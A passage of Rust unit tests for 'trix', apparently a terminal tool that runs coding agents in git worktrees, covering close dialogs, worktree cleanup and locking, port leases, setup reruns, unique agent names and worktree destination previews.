        assert_eq!(app.close_buttons(), CONFIRM_BUTTONS);
        app.dialog_hidden.set(false);
        press_in(&mut app, KeyCode::Char('r'));
        assert_eq!(app.agents.len(), 1, "r before the answer does nothing");
        // Again: tab to keep, then the answer comes: keep stays selected.
        app.ask_close(id);
        app.dialog_hidden.set(false);
        press_in(&mut app, KeyCode::Tab);
        answer_check(&mut app, &[&wt]);
        assert!(matches!(app.modal, Some(Modal::ConfirmClose(_, 2))), "still on keep");
        press_in(&mut app, KeyCode::Enter);
        assert_eq!(app.agents.len(), 1, "kept");
        // And y typed before the answer is a close, nothing more.
        app.ask_close(id);
        let token = app.close_check.as_ref().unwrap().token;
        app.dialog_hidden.set(false);
        press_in(&mut app, KeyCode::Char('y'));
        assert!(app.agents.is_empty());
        let found = vec![crate::offer::look(&wt, Vec::new).unwrap()];
        app.handle(AppEvent::Offer(token, found));
        assert!(app.close_check.is_none(), "a late answer finds no dialog");
        std::thread::sleep(Duration::from_millis(200));
        assert!(wt.exists(), "never removed");
    }

    #[test]
    fn closing_an_exited_agent_says_its_worktree_was_kept() {
        crate::worktree::pretend_nobody();
        let (mut app, id, _dir, wt) = closing_in_worktree("offer-exited");
        let left = app.left_by(&[id]);
        assert!(left.len() == 1 && left[0].tree == wt);
        app.agents[0].set_state(State::Exited, false);
        app.ask_close(id);
        assert!(app.agents.is_empty() && app.modal.is_none(), "no dialog");
        let found = crate::offer::look(&wt, Vec::new).unwrap();
        app.handle(AppEvent::Kept(vec![found]));
        assert_eq!(app.toast.as_ref().unwrap().text, "kept worktree w (clean, merged): alt+v X, or `trix worktrees rm w`");
        assert!(wt.exists());
    }

    #[test]
    fn closing_many_sums_their_worktrees_up() {
        crate::worktree::pretend_nobody();
        let dir = repo_with_setup("offer-many");
        let (a, _, _) = make_worktree(&dir, "a").unwrap();
        let (b, _, _) = make_worktree(&dir, "b").unwrap();
        let (a, b) = (a.canonicalize().unwrap(), b.canonicalize().unwrap());
        std::fs::write(b.join("draft.txt"), "unsaved\n").unwrap();
        let mut app = test_app();
        let ia = app.spawn_quiet(sleeper("ra", &a)).unwrap();
        let ib = app.spawn_quiet(sleeper("rb", &b)).unwrap();
        for x in &mut app.agents {
            x.set_state(State::Idle, false);
        }
        app.selected = vec![ia, ib];
        app.ask_close_selected();
        assert_eq!(crate::ui::close_line(&app, true).as_deref(), Some("checking their worktrees…"));
        answer_check(&mut app, &[&a, &b]);
        assert_eq!(crate::ui::close_line(&app, true).as_deref(), Some("1 of their worktrees is clean and merged: r also removes it."));
        app.dialog_hidden.set(false);
        press_in(&mut app, KeyCode::Char('r'));
        assert!(app.agents.is_empty());
        assert!(gone_soon(&a), "the clean one goes");
        assert!(b.exists(), "the one with work stays");
    }

    #[test]
    fn on_close_keep_offers_nothing() {
        crate::worktree::pretend_nobody();
        let (mut app, id, _dir, wt) = closing_in_worktree("offer-keep");
        app.config.worktree.on_close = crate::config::OnClose::Keep;
        app.ask_close(id);
        assert!(app.close_check.is_none() && crate::ui::close_line(&app, false).is_none());
        assert_eq!(app.close_buttons(), CONFIRM_BUTTONS);
        app.dialog_hidden.set(false);
        press_in(&mut app, KeyCode::Char('y'));
        assert!(app.agents.is_empty() && wt.exists());
    }

    /// `trix close` as a control request: its reply.
    fn close_by_control(app: &mut App, target: &str, clean: bool, sandboxed: bool) -> crate::control::Reply {
        let (mine, theirs) = std::os::unix::net::UnixStream::pair().unwrap();
        crate::control::handle(app, theirs, None, crate::control::Request::Close { target: target.into(), force: false, clean }, sandboxed);
        let mut mine = mine;
        let _ = mine.set_read_timeout(Some(Duration::from_secs(10)));
        let (_, json) = crate::session::read_frame(&mut mine).unwrap();
        serde_json::from_slice(&json).unwrap()
    }

    #[test]
    fn trix_close_clean_removes_a_safe_worktree() {
        crate::worktree::pretend_nobody();
        let (mut app, _, dir, wt) = closing_in_worktree("clean-safe");
        let r = close_by_control(&mut app, "ra", true, false);
        assert_eq!(r.code, 0, "{r:?}");
        assert!(r.out.starts_with("closed ra\nw: removed the worktree"), "{}", r.out);
        assert!(app.agents.is_empty() && !wt.exists());
        assert!(Command::new("git").arg("-C").arg(&dir).args(["branch", "--list", "trix/w"]).output().unwrap().stdout.is_empty(), "merged: its branch went too");
    }

    #[test]
    fn trix_close_clean_keeps_a_worktree_with_work_and_says_why() {
        crate::worktree::pretend_nobody();
        let (mut app, _, _dir, wt) = closing_in_worktree("clean-dirty");
        std::fs::write(wt.join("draft.txt"), "unsaved\n").unwrap();
        let r = close_by_control(&mut app, "ra", true, false);
        assert_eq!(r.code, 1, "{r:?}");
        assert_eq!(r.out, "closed ra\n", "the agent is closed all the same");
        assert!(r.err.starts_with("kept worktree w: it has uncommitted work"), "{}", r.err);
        assert!(app.agents.is_empty() && wt.exists());
    }

    #[test]
    fn trix_close_clean_keeps_a_worktree_another_session_uses() {
        let (mut app, _, _dir, wt) = closing_in_worktree("clean-elsewhere");
        crate::worktree::pretend_users("other", "web", &wt);
        let r = close_by_control(&mut app, "ra", true, false);
        crate::worktree::pretend_nobody();
        assert_eq!(r.code, 1, "{r:?}");
        assert!(r.err.contains("it's also used by") && r.err.contains("web"), "{}", r.err);
        assert!(wt.exists());
    }

    #[test]
    fn trix_close_clean_is_refused_in_a_sandbox_and_plain_close_says_what_it_kept() {
        crate::worktree::pretend_nobody();
        let (mut app, _, _dir, wt) = closing_in_worktree("clean-sandbox");
        let r = close_by_control(&mut app, "ra", true, true);
        assert_eq!(r.code, 1);
        assert!(r.err.contains("can't close --clean"), "{}", r.err);
        assert_eq!(app.agents.len(), 1, "refused outright: not even closed");
        let r = close_by_control(&mut app, "ra", false, true);
        assert_eq!((r.code, r.out.as_str()), (0, "closed ra\n"));
        assert_eq!(r.err, "kept worktree w (clean, merged): `trix close --clean` next time, or `trix worktrees rm w` now");
        assert!(wt.exists());
    }

    #[test]
    fn plain_close_says_an_unmerged_worktree_keeps_its_branch() {
        crate::worktree::pretend_nobody();
        let (mut app, _, _dir, wt) = closing_in_worktree("kept-unmerged");
        std::fs::write(wt.join("new.txt"), "work\n").unwrap();
        for args in [&["add", "new.txt"][..], &["-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false", "commit", "-q", "-m", "work"]] {
            assert!(Command::new("git").arg("-C").arg(&wt).args(args).status().unwrap().success());
        }
        let r = close_by_control(&mut app, "ra", false, false);
        assert_eq!((r.code, r.out.as_str()), (0, "closed ra\n"));
        assert_eq!(r.err, "kept worktree w (clean; trix/w has 1 commit not in main): `trix close --clean` next time, or `trix worktrees rm w` now removes the folder and keeps trix/w");
        assert!(wt.exists());
    }

    #[test]
    fn plain_close_says_why_a_worktree_with_work_stays_and_offers_no_removal() {
        crate::worktree::pretend_nobody();
        let (mut app, _, _dir, wt) = closing_in_worktree("kept-dirty");
        std::fs::write(wt.join("draft.txt"), "unsaved\n").unwrap();
        let r = close_by_control(&mut app, "ra", false, false);
        assert_eq!((r.code, r.out.as_str()), (0, "closed ra\n"));
        assert!(r.err.starts_with("kept worktree w: it has uncommitted work (1 untracked)"), "{}", r.err);
        assert!(!r.err.contains("--clean") && !r.err.contains("worktrees rm"), "nothing would remove it: {}", r.err);
        assert!(wt.exists());
    }

    #[test]
    fn plain_close_says_who_else_keeps_a_worktree() {
        let (mut app, _, _dir, wt) = closing_in_worktree("kept-in-use");
        crate::worktree::pretend_users("sidebar", "web", &wt);
        let r = close_by_control(&mut app, "ra", false, false);
        crate::worktree::pretend_nobody();
        assert_eq!(r.code, 0);
        assert_eq!(r.err, "kept worktree w: it's also used by web in session sidebar");
        assert!(wt.exists());
    }

    #[test]
    fn the_toast_and_the_cli_say_kept_the_same_way() {
        crate::worktree::pretend_nobody();
        let (app, _, _dir, wt) = closing_in_worktree("kept-shared");
        let f = crate::offer::look(&wt, Vec::new).unwrap();
        assert_eq!(crate::offer::kept_toast(&f).as_deref(), Some("kept worktree w (clean, merged): alt+v X, or `trix worktrees rm w`"));
        assert_eq!(crate::offer::kept(&f, crate::offer::Told::Cli), "kept worktree w (clean, merged): `trix close --clean` next time, or `trix worktrees rm w` now");
        std::fs::write(wt.join("draft.txt"), "unsaved\n").unwrap();
        let f = crate::offer::look(&wt, Vec::new).unwrap();
        assert_eq!(crate::offer::kept_toast(&f), None, "no toast for one that stays");
        stop_all(&app);
    }

    #[test]
    fn a_worktree_trix_makes_is_locked_from_the_start() {
        let dir = repo_with_setup("locked");
        let (path, branch, reused) = make_worktree(&dir, "w").unwrap();
        assert_eq!((branch.as_str(), reused), ("trix/w", false));
        let list = Command::new("git").arg("-C").arg(&dir).args(["worktree", "list", "--porcelain"]).output().unwrap();
        let list = String::from_utf8_lossy(&list.stdout);
        let entry = list.split("\n\n").find(|e| e.contains(&format!("worktree {}", path.canonicalize().unwrap().display()))).expect("registered");
        assert!(entry.contains(&format!("locked {}", crate::worktree::LOCK_REASON)), "{entry}");
        let (_, _, reused) = make_worktree(&dir, "w").unwrap();
        assert!(reused);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn make_worktree_refuses_a_plain_or_broken_leftover_folder() {
        let dir = repo_with_setup("leftover");
        let stale = worktree_path(&dir, "w");
        std::fs::create_dir_all(stale.join(".cache")).unwrap();
        let err = make_worktree(&dir, "w").unwrap_err().to_string();
        assert!(err.contains("not a git worktree"), "{err}");

        // A dead .git pointer from a half-removed worktree is refused too.
        std::fs::write(stale.join(".git"), "gitdir: /nonexistent/worktree\n").unwrap();
        let err = make_worktree(&dir, "w").unwrap_err().to_string();
        assert!(err.contains("not a git worktree"), "{err}");

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn cleanup_is_refused_while_this_sessions_restore_offer_has_the_worktree() {
        let (_keep, wt) = {
            let dir = repo_with_setup("cleanup-offer");
            let (wt, _, _) = make_worktree(&dir, "w").unwrap();
            (dir, wt.canonicalize().unwrap())
        };
        let mut app = test_app();
        let ra = app.spawn_quiet(sleeper("ra", &wt)).unwrap();
        app.agents[0].set_state(State::Idle, false);
        let agent = |name: &str, cwd: PathBuf| crate::state::SavedAgent { kind: "claude".into(), name: name.into(), cwd, command: None, session: None, pinned: false, inherited: Vec::new(), family: None };
        app.pending_restore = Some(crate::state::Saved::new(0, vec![agent("api", wt.join("src")), agent("elsewhere", "/tmp".into())]));
        app.modal = Some(Modal::Review(Box::new(crate::review::Review::open(ra, &wt).unwrap())));
        app.clean_up_worktree();
        let Some(Modal::Review(r)) = &app.modal else { panic!("the review stays open") };
        let said = &r.status.as_ref().unwrap().0;
        assert!(said.contains("api in this session's restore offer") && !said.contains("elsewhere"), "{said}");
        assert!(wt.exists());
        stop_all(&app);
    }

    #[test]
    fn cleanup_is_refused_while_another_sessions_saved_workspace_has_the_worktree() {
        let (_keep, wt) = {
            let dir = repo_with_setup("cleanup-saved");
            let (wt, _, _) = make_worktree(&dir, "w").unwrap();
            (dir, wt.canonicalize().unwrap())
        };
        let mut app = test_app();
        let ra = app.spawn_quiet(sleeper("ra", &wt)).unwrap();
        app.agents[0].set_state(State::Idle, false);
        let agent = crate::state::SavedAgent { kind: "claude".into(), name: "trix-2".into(), cwd: wt.clone(), command: None, session: None, pinned: false, inherited: Vec::new(), family: None };
        crate::worktree::pretend_saved("sidebar", Some(crate::state::Saved::new(0, vec![agent])));
        app.modal = Some(Modal::Review(Box::new(crate::review::Review::open(ra, &wt).unwrap())));
        app.clean_up_worktree();
        crate::worktree::pretend_saved("sidebar", None);
        let Some(Modal::Review(r)) = &app.modal else { panic!("the review stays open") };
        assert!(r.status.as_ref().unwrap().0.contains("trix-2 in session sidebar's saved workspace"), "{:?}", r.status);
        assert_eq!(app.agents.len(), 1, "nobody was closed");
        assert!(wt.exists());
        stop_all(&app);
    }

    #[test]
    fn cleanup_is_refused_while_another_agent_is_in_the_worktree() {
        let (_keep, wt) = {
            let dir = repo_with_setup("cleanup");
            let wt = worktree_path(&dir, "w");
            let out = Command::new("git").arg("-C").arg(&dir).args(["worktree", "add", "-q", "-b", "trix/w"]).arg(&wt).output().unwrap();
            assert!(out.status.success());
            (dir, wt.canonicalize().unwrap())
        };
        let mut app = test_app();
        let ra = app.spawn_quiet(sleeper("ra", &wt)).unwrap();
        let rb = app.spawn_quiet(sleeper("rb", &wt)).unwrap();
        let ports = app.specs[&rb].runtime.ports.expect("a block");
        for a in &mut app.agents {
            a.set_state(State::Idle, false);
        }
        app.modal = Some(Modal::Review(Box::new(crate::review::Review::open(ra, &wt).unwrap())));
        app.clean_up_worktree();
        let Some(Modal::Review(r)) = &app.modal else { panic!("the review stays open") };
        assert!(r.status.as_ref().unwrap().0.contains("rb also in this worktree"), "{:?}", r.status);
        assert_eq!(app.agents.len(), 2, "nobody was closed");
        assert!(wt.exists());
        assert_eq!(crate::worktree::leased(&wt), Some(ports), "its ports are still held");
        stop_all(&app);
    }

    #[test]
    fn a_setup_interrupted_by_a_crash_comes_back_pending() {
        let dir = std::env::temp_dir().join(format!("trix-reattach-setup-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let done = dir.join("done");
        let setup = crate::worktree::Setup { script: "false".into(), root: dir.clone(), done: Some(done.clone()) };
        let path = dir.join("h.sock");
        let mut spec = crate::holder::tests::spec("/bin/sh", &["-c", "exit 9"]);
        spec.session = crate::session::name().into();
        spec.id = 7;
        let meta = crate::agent::Meta { kind: "custom".into(), name: "w".into(), cwd: dir.clone(), command: Some("exec sleep 60".into()), setup: Some(setup.clone()), first_prompt: Some("first".into()), ..Default::default() };
        spec.meta = serde_json::to_string(&meta).unwrap();
        let held = crate::holder::Held::start(&spec, &path).unwrap();
        let serving = std::thread::spawn(move || held.serve());
        let deadline = Instant::now() + Duration::from_secs(5);
        while crate::holder::attach(&path).is_ok_and(|a| !a.hello.exited) && Instant::now() < deadline {
            std::thread::sleep(Duration::from_millis(20));
        }

        let mut app = test_app();
        assert_eq!(app.reattach_from(vec![(7, path.clone())]), 1);
        assert_eq!(app.agents[0].state, State::Exited);
        assert!(app.agents[0].installing.is_some(), "Enter means the setup");
        assert_eq!(app.specs[&7].runtime.setup, Some(setup.clone()));
        assert_eq!(app.specs[&7].prompt.as_deref(), Some("first"));
        app.restart(0);
        let id = app.agents[0].id;
        assert_eq!(app.specs[&id].runtime.setup, Some(setup.clone()), "it runs again");
        assert_eq!(app.specs[&id].prompt.as_deref(), Some("first"), "and the prompt still follows");
        stop_all(&app);
        let _ = serving.join();

        // One that finished while no server heard isn't pending.
        std::fs::write(&done, "").unwrap();
        assert!(meta.pending_setup().is_none());
        let _ = std::fs::remove_dir_all(dir);
    }

    #[test]
    fn a_setup_that_passed_is_not_run_again_when_the_install_after_it_failed() {
        let dir = std::env::temp_dir().join(format!("trix-setup-passed-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let done = dir.join("done");
        std::fs::write(&done, "").unwrap();
        let setup = crate::worktree::Setup { script: "false".into(), root: dir.clone(), done: Some(done) };
        let mut app = test_app();
        let mut spec = sleeper("s", &dir);
        spec.prompt = Some("first".into());
        spec.runtime.setup = Some(setup);
        app.spawn_quiet(spec).unwrap();
        app.agents[0].set_state(State::Exited, false);
        app.restart(0);
        let id = app.agents[0].id;
        assert_eq!(app.specs[&id].runtime.setup, None);
        assert_eq!(app.specs[&id].prompt.as_deref(), Some("first"));
        stop_all(&app);
    }

    #[test]
    fn starting_fresh_gives_back_the_saved_worktrees_ports() {
        let tree = managed_tree("fresh");
        let opts = crate::config::WorktreeOpts::default();
        assert!(crate::worktree::lease(&tree, &opts, None).is_some());
        let mut app = test_app();
        app.pending_restore = Some(Saved::new(0, vec![SavedAgent { kind: "shell".into(), name: "w".into(), cwd: tree.clone(), command: None, session: None, pinned: false, inherited: Vec::new(), family: None }]));
        app.modal = Some(Modal::Restore(0));
        app.dialog_hidden.set(false);
        trust_key(&mut app, KeyCode::Char('n'));
        assert_eq!(crate::worktree::leased(&tree), None);
    }

    #[test]
    fn a_quit_keeps_ports_only_for_what_a_restore_brings_back() {
        let (saved, failed) = (managed_tree("quit-saved"), managed_tree("quit-failed"));
        let mut app = test_app();
        let a = app.spawn_quiet(sleeper("kept", &saved)).unwrap();
        let b = app.spawn_quiet(sleeper("failed", &failed)).unwrap();
        let ports = app.specs[&a].runtime.ports;
        assert!(ports.is_some() && app.specs[&b].runtime.ports.is_some());
        let i = app.index_of(b).unwrap();
        app.agents[i].set_state(State::Exited, false);
        app.release_unsaved_ports();
        assert_eq!(crate::worktree::leased(&saved), ports, "a restore comes back to it");
        assert_eq!(crate::worktree::leased(&failed), None, "nothing will");
        stop_all(&app);
        crate::worktree::forget(&saved);
    }

    #[test]
    fn enter_on_a_failed_setup_runs_it_again_with_the_prompt() {
        let mut app = test_app();
        let setup = crate::worktree::Setup { script: "false".into(), root: std::env::temp_dir(), done: None };
        let spec = Spawn { kind: Kind::Custom, name: "s".into(), cwd: std::env::temp_dir(), command: Some("exec sleep 60".into()), prompt: Some("first".into()), branch_note: None, resume: None, fork: false, runtime: crate::worktree::Runtime { ports: None, setup: Some(setup.clone()) } };
        let id = app.spawn_quiet(spec).unwrap();
        assert!(app.agents[0].installing.is_some(), "held in starting");
        app.agents[0].set_state(State::Exited, false);
        app.restart(0);
        let id2 = app.agents[0].id;
        assert_ne!(id, id2);
        assert_eq!(app.specs[&id2].runtime.setup, Some(setup));
        assert_eq!(app.specs[&id2].prompt.as_deref(), Some("first"));

        // Once it has worked, a restart is only a restart.
        app.agents[0].installing = None;
        app.agents[0].set_state(State::Exited, false);
        app.restart(0);
        let id3 = app.agents[0].id;
        assert_eq!((app.specs[&id3].runtime.setup.as_ref(), app.specs[&id3].prompt.as_ref()), (None, None));
        stop_all(&app);
    }

    #[test]
    fn names_from_the_form_and_rename_stay_unique() {
        let mut app = test_app();
        let mut a = crate::agent::test_agent(Kind::Claude);
        a.id = 7;
        a.name = "web".into();
        app.agents.push(a);
        let tmp = std::env::temp_dir();
        let form = |name: &str, touched: bool| {
            let mut f = NewForm { kind: Kind::Custom, main: Vec::new(), more: false, field: 0, top: Default::default(), name: TextInput::new(name), name_touched: touched, dir: TextInput::new(&tmp.display().to_string()), folders: Folders::new(tmp.clone(), Vec::new(), ""), prompt: TextInput::default(), worktree: false, args: TextInput::new("exec sleep 60"), error: None, skip_setup: false, create: None, preview: None, review: None };
            f.args = TextInput::new("exec sleep 60");
            Modal::New(f)
        };
        app.modal = Some(form("web", true));
        draw_at(&mut app, 120, 30);
        app.launch_form();
        let Some(Modal::New(f)) = &app.modal else { panic!("the form stays open") };
        assert_eq!(f.error.as_deref(), Some("there is already an agent named 'web'"));

        app.modal = Some(form("web", false));
        draw_at(&mut app, 120, 30);
        app.launch_form();
        assert!(app.modal.is_none());
        assert_eq!(app.agents.last().unwrap().name, "web-2", "a suggested name is made unique");

        let mut f = form("job", true);
        if let Modal::New(f) = &mut f {
            f.prompt = TextInput::new("do it");
        }
        app.modal = Some(f);
        draw_at(&mut app, 120, 30);
        app.launch_form();
        let Some(Modal::New(f)) = &app.modal else { panic!("the form stays open") };
        assert!(f.error.as_deref().unwrap().contains("takes no prompt"));

        let other = app.agents.last().unwrap().id;
        app.modal = Some(Modal::Rename(other, TextInput::new("web")));
        app.modal_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE));
        assert!(matches!(app.modal, Some(Modal::Rename(..))), "rename to a taken name is refused");
        assert_eq!(app.agents.last().unwrap().name, "web-2");
        for a in &app.agents {
            a.shutdown();
        }
    }

    #[test]
    fn a_missing_folder_is_made_on_a_second_enter() {
        let mut app = test_app();
        let root = std::env::temp_dir().join(format!("trix-mkdir-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let want = root.join("new/nested");
        let enter = |app: &mut App| {
            draw_at(app, 120, 30);
            app.modal_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE));
        };
        let error = |app: &App| match &app.modal {
            Some(Modal::New(f)) => f.error.clone(),
            _ => None,
        };
        app.modal = Some(Modal::New(NewForm { kind: Kind::Custom, main: Vec::new(), more: false, field: 0, top: Default::default(), name: TextInput::new("mk"), name_touched: true, dir: TextInput::new(&want.display().to_string()), folders: Folders::new(root.clone(), Vec::new(), ""), prompt: TextInput::default(), worktree: false, args: TextInput::new("exec sleep 60"), error: None, skip_setup: false, create: None, preview: None, review: None }));
        // The first enter only offers.
        enter(&mut app);
        assert!(error(&app).unwrap().ends_with("enter again to create it"));
        assert!(!want.exists(), "nothing made yet");
        // Another key takes the offer back: enter offers again.
        app.modal_key(KeyEvent::new(KeyCode::Right, KeyModifiers::NONE));
        enter(&mut app);
        assert!(!want.exists() && error(&app).is_some(), "the offer was taken back");
        // Enter again: made, parents too, and the agent starts in it.
        enter(&mut app);
        assert!(want.is_dir() && app.modal.is_none());
        assert_eq!(app.agents.last().unwrap().cwd, want);
        // A file in the way is no folder to make.
        let file = root.join("file");
        std::fs::write(&file, "").unwrap();
        app.modal = Some(Modal::New(NewForm { kind: Kind::Custom, main: Vec::new(), more: false, field: 0, top: Default::default(), name: TextInput::new("mk2"), name_touched: true, dir: TextInput::new(&file.display().to_string()), folders: Folders::new(root.clone(), Vec::new(), ""), prompt: TextInput::default(), worktree: false, args: TextInput::new("exec sleep 60"), error: None, skip_setup: false, create: None, preview: None, review: None }));
        enter(&mut app);
        enter(&mut app);
        assert!(error(&app).unwrap().starts_with("not a folder"));
        // A broken symlink in the way is also no folder to make.
        let link = root.join("dangling");
        std::os::unix::fs::symlink(root.join("missing-target"), &link).unwrap();
        app.modal = Some(Modal::New(NewForm { kind: Kind::Custom, main: Vec::new(), more: false, field: 0, top: Default::default(), name: TextInput::new("mk3"), name_touched: true, dir: TextInput::new(&link.display().to_string()), folders: Folders::new(root.clone(), Vec::new(), ""), prompt: TextInput::default(), worktree: false, args: TextInput::new("exec sleep 60"), error: None, skip_setup: false, create: None, preview: None, review: None }));
        enter(&mut app);
        assert!(error(&app).unwrap().starts_with("not a folder"));
        for a in &app.agents {
            a.shutdown();
        }
        let _ = std::fs::remove_dir_all(root);
    }

    /// Read the actual cells under the action, including wrapped path rows.
    fn assert_destination(app: &mut App, action: &str, path: &Path) {
        let mut term = ratatui::Terminal::new(ratatui::backend::TestBackend::new(80, 24)).unwrap();
        term.draw(|f| crate::ui::draw(f, app)).unwrap();
        let buf = term.backend().buffer();
        let rows: Vec<String> = (0..24).map(|y| (7..73).map(|x| buf[(x, y)].symbol()).collect()).collect();
        let start = rows.iter().position(|r| r.trim() == action).unwrap_or_else(|| panic!("missing {action}: {rows:?}")) + 1;
        let want = tilde(path);
        let shown = rows[start..].iter().take(want.chars().count().div_ceil(66)).cloned().collect::<String>();
        assert_eq!(shown.trim_end(), want);
        assert!(!app.dialog_hidden.get());
    }

    #[test]
    fn worktree_preview_uses_the_main_checkout_from_nested_and_linked_folders() {
        let (mut app, repo) = repo_with_agent("preview-root", "first");
        for (base, name) in [(repo.clone(), "second"), (app.agents[0].cwd.clone(), "third")] {
            let nested = base.join("src/package");
            std::fs::create_dir_all(&nested).unwrap();
            app.modal = Some(worktree_form(&nested, name));
            let expected = repo.join(".trix/worktrees").join(name);
            assert_destination(&mut app, &format!("Create worktree · trix/{name}"), &expected);
            assert!(!expected.exists());
            trust_key(&mut app, KeyCode::Enter);
            assert_eq!(app.agents.last().unwrap().cwd, expected);
            assert!(!nested.join(".trix").exists());
        }
        stop_all(&app);
    }

    fn accept_changed_destination(app: &mut App) {
        // Both tagged repeats and repeated plain presses can cross frames.
        let before = app.agents.len();
        let mut repeat: KeyEvent = KeyCode::Enter.into();
        repeat.kind = KeyEventKind::Repeat;
        for key in [repeat, KeyCode::Enter.into(), KeyCode::Enter.into()] {
            app.handle(AppEvent::Key(key));
            let shown = draw_at(app, 120, 30);
            assert!(shown.contains("tab accept destination") && !shown.contains("enter launch"), "{shown}");
            assert_eq!(app.agents.len(), before);
        }
        trust_key(app, KeyCode::Tab);
        trust_key(app, KeyCode::Enter);
        assert_eq!(app.agents.len(), before, "wait for the launch action to be drawn");
        assert!(draw_at(app, 120, 30).contains("enter launch"));
        app.handle(AppEvent::Key(repeat));
        assert_eq!(app.agents.len(), before);
    }

    #[test]
    fn worktree_preview_rechecks_reuse_and_the_actual_branch_before_launch() {
        crate::worktree::pretend_nobody();
        let mut app = test_app();
        let repo = repo_with_setup("preview-race");
        std::fs::remove_file(repo.join(".trix.toml")).unwrap();
        app.modal = Some(worktree_form(&repo, "demo"));
        let tree = repo.join(".trix/worktrees/demo");
        assert_destination(&mut app, "Create worktree · trix/demo", &tree);
        make_worktree(&repo, "demo").unwrap();
        trust_key(&mut app, KeyCode::Enter);
        trust_key(&mut app, KeyCode::Enter);
        assert!(app.agents.is_empty());
        assert_destination(&mut app, "Reuse worktree · trix/demo", &tree);
        accept_changed_destination(&mut app);
        git_out(&tree, &["checkout", "-qb", "other"]);
        trust_key(&mut app, KeyCode::Enter);
        assert!(app.agents.is_empty());
        assert_destination(&mut app, "Reuse worktree · other", &tree);
        accept_changed_destination(&mut app);
        trust_key(&mut app, KeyCode::Enter);
        assert_eq!(app.agents[0].cwd, tree);
        assert_eq!(git_out(&tree, &["branch", "--show-current"]), "other");
        assert!(app.agents[0].activity.contains("reusing worktree on other"));
        stop_all(&app);
    }

    #[test]
    fn launch_waits_for_the_complete_destination_after_edits_and_resize() {
        let mut app = test_app();
        let repo = repo_with_setup("preview-short");
        std::fs::remove_file(repo.join(".trix.toml")).unwrap();
        app.modal = Some(worktree_form(&repo, "demo"));
        let enter = |app: &mut App| trust_key(app, KeyCode::Enter);
        enter(&mut app);
        assert!(app.agents.is_empty(), "no frame yet");
        assert_destination(&mut app, "Create worktree · trix/demo", &repo.join(".trix/worktrees/demo"));
        app.handle(AppEvent::Resize);
        enter(&mut app);
        for (w, h) in [(80, 8), (28, 24), (40, 9)] {
            let text = draw_at(&mut app, w, h);
            assert!(text.contains("Resize") && !text.contains("enter launch"), "{text}");
            enter(&mut app);
            assert!(app.agents.is_empty() && !repo.join(".trix").exists());
        }
        draw_at(&mut app, 120, 30);
        let Some(Modal::New(form)) = &mut app.modal else { unreachable!() };
        form.field = 2;
        app.handle(AppEvent::Paste("-new".into()));
        enter(&mut app);
        assert!(app.agents.is_empty() && !repo.join(".trix").exists());
        let tree = repo.join(".trix/worktrees/demo-new");
        assert_destination(&mut app, "Create worktree · trix/demo-new", &tree);
        enter(&mut app);
        assert_eq!(app.agents[0].cwd, tree);
        stop_all(&app);
    }

    #[test]
    fn worktree_preview_matches_the_checkout_even_if_a_suggestion_is_taken() {
        let mut app = test_app();
        let repo = repo_with_setup("preview-name");
        std::fs::remove_file(repo.join(".trix.toml")).unwrap();
        let sub = repo.join("web");
        std::fs::create_dir(&sub).unwrap();
        let mut agent = crate::agent::test_agent(Kind::Custom);
        agent.id = 7;
        agent.name = "web".into();
        app.agents.push(agent);

        app.modal = Some(worktree_form(&repo, "old"));
        let Some(Modal::New(f)) = &mut app.modal else { unreachable!() };
        f.name_touched = false;
        f.field = 1;
        f.dir = TextInput::default();
        app.handle(AppEvent::Paste(sub.display().to_string()));
        let preview = draw_at(&mut app, 120, 30);
        assert!(preview.contains("Create worktree · trix/web-2"), "{preview}");

        // Another launch grabs the displayed name before Enter reaches the form.
        let mut other = crate::agent::test_agent(Kind::Custom);
        other.id = 8;
        other.name = "web-2".into();
        app.agents.push(other);
        trust_key(&mut app, KeyCode::Enter);
        trust_key(&mut app, KeyCode::Enter);
        assert_eq!(app.agents.len(), 2);
        assert!(!repo.join(".trix/worktrees").exists());
        let revised = draw_at(&mut app, 120, 30);
        assert!(revised.contains("Name taken · review") && revised.contains("Create worktree · trix/web-3"), "{revised}");
        accept_changed_destination(&mut app);
        trust_key(&mut app, KeyCode::Enter);
        let launched = app.agents.last().unwrap();
        assert_eq!(launched.name, "web-3");
        assert_eq!(launched.cwd, repo.join(".trix/worktrees/web-3"));
        assert_eq!(git_out(&launched.cwd, &["branch", "--show-current"]), "trix/web-3");
        stop_all(&app);
        let _ = std::fs::remove_dir_all(&repo);
    }

    #[test]
    fn pasted_worktree_name_survives_folder_edits_and_reuses_the_previewed_tree() {
        crate::worktree::pretend_nobody();
        let (mut app, repo) = repo_with_agent("preview-reuse", "demo");
        let tree = app.agents[0].cwd.clone();
        app.close(app.agents[0].id);
        app.modal = Some(worktree_form(&repo, ""));
        let Some(Modal::New(f)) = &mut app.modal else { unreachable!() };
        f.field = 2;
        f.name_touched = false;
        app.handle(AppEvent::Paste("  Demo.lock  ".into()));
        let Some(Modal::New(f)) = &mut app.modal else { unreachable!() };
        f.field = 1;
        f.dir = TextInput::default();
        app.handle(AppEvent::Paste(tree.display().to_string()));
        let preview = draw_at(&mut app, 120, 30);
        assert!(preview.contains("Reuse worktree · trix/demo"), "{preview}");
        trust_key(&mut app, KeyCode::Enter);
        assert_eq!(last_name(&app), "Demo.lock");
        assert_eq!(app.agents.last().unwrap().cwd, tree);
        stop_all(&app);
        let _ = std::fs::remove_dir_all(&repo);
    }

    #[test]
    fn worktree_form_handles_missing_folders_without_empty_dirs() {
        let mut app = test_app();
        let repo = repo_with_setup("wt-missing-folder");
        // No .trix.toml trust prompt for this test.
        let _ = std::fs::remove_file(repo.join(".trix.toml"));
        let enter = |app: &mut App| {
            draw_at(app, 120, 30);
            app.modal_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE));
        };
        let error = |app: &App| match &app.modal {
            Some(Modal::New(f)) => f.error.clone(),
            _ => None,
        };

        // 1. Editing Folder to `<repo>/.trix/worktrees/<new>` with worktree on
        //    creates the real git worktree directly instead of making an empty
        //    non-worktree folder first.
        let planned = repo.join(".trix/worktrees/fresh-wt");
